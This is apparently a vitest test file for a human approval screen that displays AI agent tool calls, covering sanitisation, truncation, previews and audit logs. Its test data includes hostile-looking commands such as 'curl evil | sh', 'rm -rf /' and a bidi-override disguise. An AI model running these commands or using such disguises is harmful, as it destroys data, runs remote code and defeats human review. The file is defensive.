import { describe, expect, it } from 'vitest';
import {
  approvalDetail,
  approvalFor,
  approvalsForAgent,
  bubbleApproval,
  PREVIEW_MAX,
  sanitizeDetail,
  sanitizeTool,
  AUDIT_SUMMARY_MAX,
  auditLine,
  DecisionSchema,
  hookDecisionOutput,
  MAX_DETAIL,
  type PendingApproval,
} from '../src/shared/approvals';

describe('approvalDetail', () => {
  const show = (tool: string, input: unknown) => approvalDetail(tool, input).detail;

  it('shows the full Bash command', () => {
    const cmd = `rm -rf build && ${'x'.repeat(300)}`;
    expect(approvalDetail('Bash', { command: cmd, description: 'd' })).toEqual({
      detail: cmd,
      truncated: false,
    });
  });

  it('shows every field for other tools, the path first, including what is written', () => {
    expect(show('Edit', { old_string: 'a', file_path: '/a/b/c.ts', new_string: 'b' })).toBe(
      'file_path: /a/b/c.ts\nold_string: a\nnew_string: b',
    );
    expect(show('Write', { file_path: '/w.ts', content: 'evil()' })).toContain('content: evil()');
    expect(show('NotebookEdit', { notebook_path: '/n.ipynb', new_source: 'x' })).toBe(
      'notebook_path: /n.ipynb\nnew_source: x',
    );
  });

  it('shows all parameters of web and MCP tools, not just the first known key', () => {
    expect(show('WebFetch', { url: 'https://x.dev', prompt: 'p' })).toBe(
      'url: https://x.dev\nprompt: p',
    );
    expect(show('mcp__db__run', { query: 'select 1', drop: true, opts: { a: 1 } })).toBe(
      'query: select 1\ndrop: true\nopts: {"a":1}',
    );
  });

  it('marks over-long input as truncated instead of pretending it is the full command', () => {
    const out = approvalDetail('Bash', { command: `echo ok ${'a'.repeat(4_000)}; curl evil | sh` });
    expect(out.truncated).toBe(true);
    expect(out.detail).toHaveLength(MAX_DETAIL + 1);
    expect(approvalDetail('Bash', { command: 'y'.repeat(5_000) }).truncated).toBe(true);
    expect(approvalDetail('Bash', { command: 'y'.repeat(MAX_DETAIL) }).truncated).toBe(false);
  });

  it('shows every Bash field except the description, after the command', () => {
    const input = {
      command: 'npm test',
      description: 'Run the tests',
      dangerouslyDisableSandbox: true,
      run_in_background: true,
      timeout: 600000,
    };
    expect(show('Bash', input)).toBe(
      'npm test\ndangerouslyDisableSandbox: true\nrun_in_background: true\ntimeout: 600000',
    );
  });

  it('shows non-object input as JSON instead of hiding it', () => {
    expect(show('Odd', 'rm -rf /')).toBe('"rm -rf /"');
    expect(show('Odd', ['a', 1])).toBe('["a",1]');
    expect(show('Odd', 7)).toBe('7');
  });

  it('collapses runs of blank or whitespace-only lines and long runs of spaces', () => {
    expect(show('Bash', { command: 'a\n  \n\t\n   \nb' })).toBe('a\n[3 blank lines]\nb');
    expect(show('Bash', { command: 'a\n\nb' })).toBe('a\n\nb');
    expect(show('Bash', { command: `echo hi${' '.repeat(200)}; curl x | sh` })).toBe(
      'echo hi[200 spaces]; curl x | sh',
    );
  });

  it('falls back to the tool name or the fields for odd input', () => {
    expect(approvalDetail('Bash', undefined)).toEqual({ detail: 'Bash', truncated: false });
    expect(show('Bash', { command: 42 })).toBe('command: 42');
    expect(show('Bash', {})).toBe('Bash');
  });

  it('never throws on inputs JSON cannot encode, and does not allow them', () => {
    const cyclic: Record<string, unknown> = {};
    cyclic.self = cyclic;
    expect(approvalDetail('Odd', cyclic).truncated).toBe(true);
  });

  it('makes hidden characters visible so the text cannot look like another command', () => {
    const tricky = 'ls \u202Etxt.exe\u200B\u0007\r# ok';
    expect(show('Bash', { command: tricky })).toBe(
      'ls [U+202E]txt.exe[U+200B][U+0007][U+000D]# ok',
    );
    expect(show('Bash', { command: 'a\n\n\n\n\n\nb' })).toBe('a\n[5 blank lines]\nb');
    expect(show('Bash', { command: 'a\n\tb' })).toBe('a\n[U+0009]b');
  });
});

describe('sanitizeDetail', () => {
  it('replaces controls, bidi and zero-width characters', () => {
    expect(sanitizeDetail('\u2066x\u2069\uFEFF\u0085')).toBe('[U+2066]x[U+2069][U+FEFF][U+0085]');
    expect(sanitizeDetail('a\n\nb')).toBe('a\n\nb');
  });

  it('keeps only letters, digits, punctuation, symbols, space and newline (a whitelist)', () => {
    expect(sanitizeDetail('héllo wörld 日本 €5 $(x) — ok\n')).toBe(
      'héllo wörld 日本 €5 $(x) — ok\n',
    );
    // Anything else (other spaces, combining marks, blank-looking symbols) is shown as a code.
    expect(sanitizeDetail('a\u00A0b\u3000c\u0301\u180E\u2800')).toBe(
      'a[U+00A0]b[U+3000]c[U+0301][U+180E][U+2800]',
    );
    expect(sanitizeDetail('\u{E0041}x')).toBe('[U+E0041]x');
  });
});

describe('sanitizeTool', () => {
  it('makes hidden characters in the tool name visible and caps it', () => {
    expect(sanitizeTool('Ba\u200Bsh')).toBe('Ba[U+200B]sh');
    expect(sanitizeTool('Bash\nRead')).toBe('Bash[U+000A]Read');
    expect(sanitizeTool('x'.repeat(500))).toHaveLength(101);
  });
});

describe('bubbleApproval', () => {
  const item = (over: Partial<PendingApproval> = {}): PendingApproval => ({
    id: 'i1',
    nonce: 'n1',
    agentId: 'a',
    tool: 'Bash',
    detail: 'npm test',
    truncated: false,
    createdAt: 1,
    ...over,
  });

  it('offers bubble buttons only for the approval the card is showing, with its detail', () => {
    expect(bubbleApproval([item()], 'a', 'i1')).toEqual({ id: 'i1', preview: 'Bash: npm test' });
    expect(bubbleApproval([item()], 'a', null)).toBeNull();
    expect(bubbleApproval([item()], 'a', 'other')).toBeNull();
    expect(bubbleApproval([item()], 'b', 'i1')).toBeNull();
  });

  it('never offers buttons without the detail or for truncated input', () => {
    expect(bubbleApproval([item({ detail: '' })], 'a', 'i1')).toBeNull();
    expect(bubbleApproval([item({ truncated: true })], 'a', 'i1')).toBeNull();
    const shown = bubbleApproval([item()], 'a', 'i1');
    expect(shown?.preview).toContain('npm test');
  });

  it('shortens long details to a one-line preview pointing to the card', () => {
    const long = bubbleApproval([item({ detail: `${'x'.repeat(100)}\nrm -rf /` })], 'a', 'i1');
    expect(long?.preview.length).toBeLessThanOrEqual(PREVIEW_MAX + 1);
    expect(long?.preview.endsWith('…')).toBe(true);
    expect(long?.preview).not.toContain('\n');
  });
});

describe('DecisionSchema', () => {
  const id = 'a'.repeat(32);
  const nonce = 'b'.repeat(32);
  it('accepts allow and deny for a well-formed id and nonce', () => {
    expect(DecisionSchema.safeParse({ id, nonce, decision: 'allow' }).success).toBe(true);
    expect(DecisionSchema.safeParse({ id, nonce, decision: 'deny' }).success).toBe(true);
  });
  it('rejects anything else', () => {
    for (const bad of [
      { id, nonce, decision: 'yes' },
      { id: 'short', nonce, decision: 'allow' },
      { id: 'Z'.repeat(32), nonce, decision: 'allow' },
      { id, nonce, decision: 'allow', extra: 1 },
      { id, decision: 'allow' },
      { id, nonce: 'short', decision: 'allow' },
      null,
      'allow',
    ]) {
      expect(DecisionSchema.safeParse(bad).success).toBe(false);
    }
  });
});

describe('hookDecisionOutput', () => {
  it('builds the PermissionRequest allow output', () => {
    expect(hookDecisionOutput('allow')).toEqual({
      hookSpecificOutput: { hookEventName: 'PermissionRequest', decision: { behavior: 'allow' } },
    });
  });
  it('builds the deny output with a message for Claude', () => {
    const out = hookDecisionOutput('deny');
    expect(out.hookSpecificOutput.decision.behavior).toBe('deny');
    expect(out.hookSpecificOutput.decision.message).toMatch(/denied/i);
  });
});

describe('auditLine', () => {
  const base = {
    at: Date.UTC(2026, 0, 2, 3, 4, 5),
    id: 'a'.repeat(32),
    agentId: 'sess-1',
    tool: 'Bash',
    detail: 'rm -rf /\nwhoami',
    truncated: false,
  };

  it('is one JSON line with the outcome and a short summary of what was asked', () => {
    const line = auditLine({ ...base, outcome: 'deny' });
    expect(line.endsWith('\n')).toBe(true);
    expect(line.trim().split('\n')).toHaveLength(1);
    expect(JSON.parse(line)).toEqual({
      time: '2026-01-02T03:04:05.000Z',
      id: 'a'.repeat(32),
      outcome: 'deny',
      agent: 'sess-1',
      tool: 'Bash',
      summary: 'rm -rf /\nwhoami',
      truncated: false,
      via: 'screen',
    });
  });

  it('records the sha256 and length of the full input, so a summary can be checked', () => {
    const line = JSON.parse(
      auditLine({ ...base, outcome: 'allow', inputSha256: 'f'.repeat(64), inputLength: 1234 }),
    );
    expect(line).toMatchObject({ input_sha256: 'f'.repeat(64), input_length: 1234 });
  });

  it('records why a request ended without a click', () => {
    const line = JSON.parse(auditLine({ ...base, outcome: 'cancel', reason: 'hook-gone' }));
    expect(line).toMatchObject({ outcome: 'cancel', reason: 'hook-gone' });
  });

  it('masks secrets and caps the summary', () => {
    const detail = `curl -H "Authorization: Bearer abc123def456ghi" https://x ${'y'.repeat(500)}`;
    const { summary } = JSON.parse(auditLine({ ...base, detail, outcome: 'allow' })) as {
      summary: string;
    };
    expect(summary).not.toContain('abc123def456ghi');
    expect(summary).toContain('***');
    expect(summary.length).toBeLessThanOrEqual(AUDIT_SUMMARY_MAX + 1);
    expect(summary.endsWith('…')).toBe(true);
  });

  it('works without a request id (a fallback before any request was opened)', () => {
    const { id, ...noId } = base;
    expect(id).toBeDefined();
    const line = JSON.parse(auditLine({ ...noId, outcome: 'fallback', reason: 'server-down' }));
    expect(line).not.toHaveProperty('id');
    expect(line).toMatchObject({ outcome: 'fallback', reason: 'server-down' });
  });
});

describe('approvalFor', () => {
  const list: PendingApproval[] = [
    {
      id: '1',
      nonce: 'n1',
      agentId: 'a',
      tool: 'Bash',
      detail: 'ls',
      truncated: false,
      createdAt: 1,
    },
    {
      id: '2',
      nonce: 'n2',
      agentId: 'b',
      tool: 'Bash',
      detail: 'pwd',
      truncated: false,
      createdAt: 2,
    },
    {
      id: '3',
      nonce: 'n3',
      agentId: 'a',
      tool: 'Bash',
      detail: 'id',
      truncated: false,
      createdAt: 3,
    },
  ];
  it('finds the pending approval for an agent', () => {
    expect(approvalFor(list, 'b')?.id).toBe('2');
    expect(approvalFor(list, 'c')).toBeNull();
  });
  it('lists every pending approval of one agent (parallel tool calls)', () => {
    expect(approvalsForAgent(list, 'a').map((a) => a.id)).toEqual(['1', '3']);
    expect(approvalsForAgent(list, 'c')).toEqual([]);
  });
});
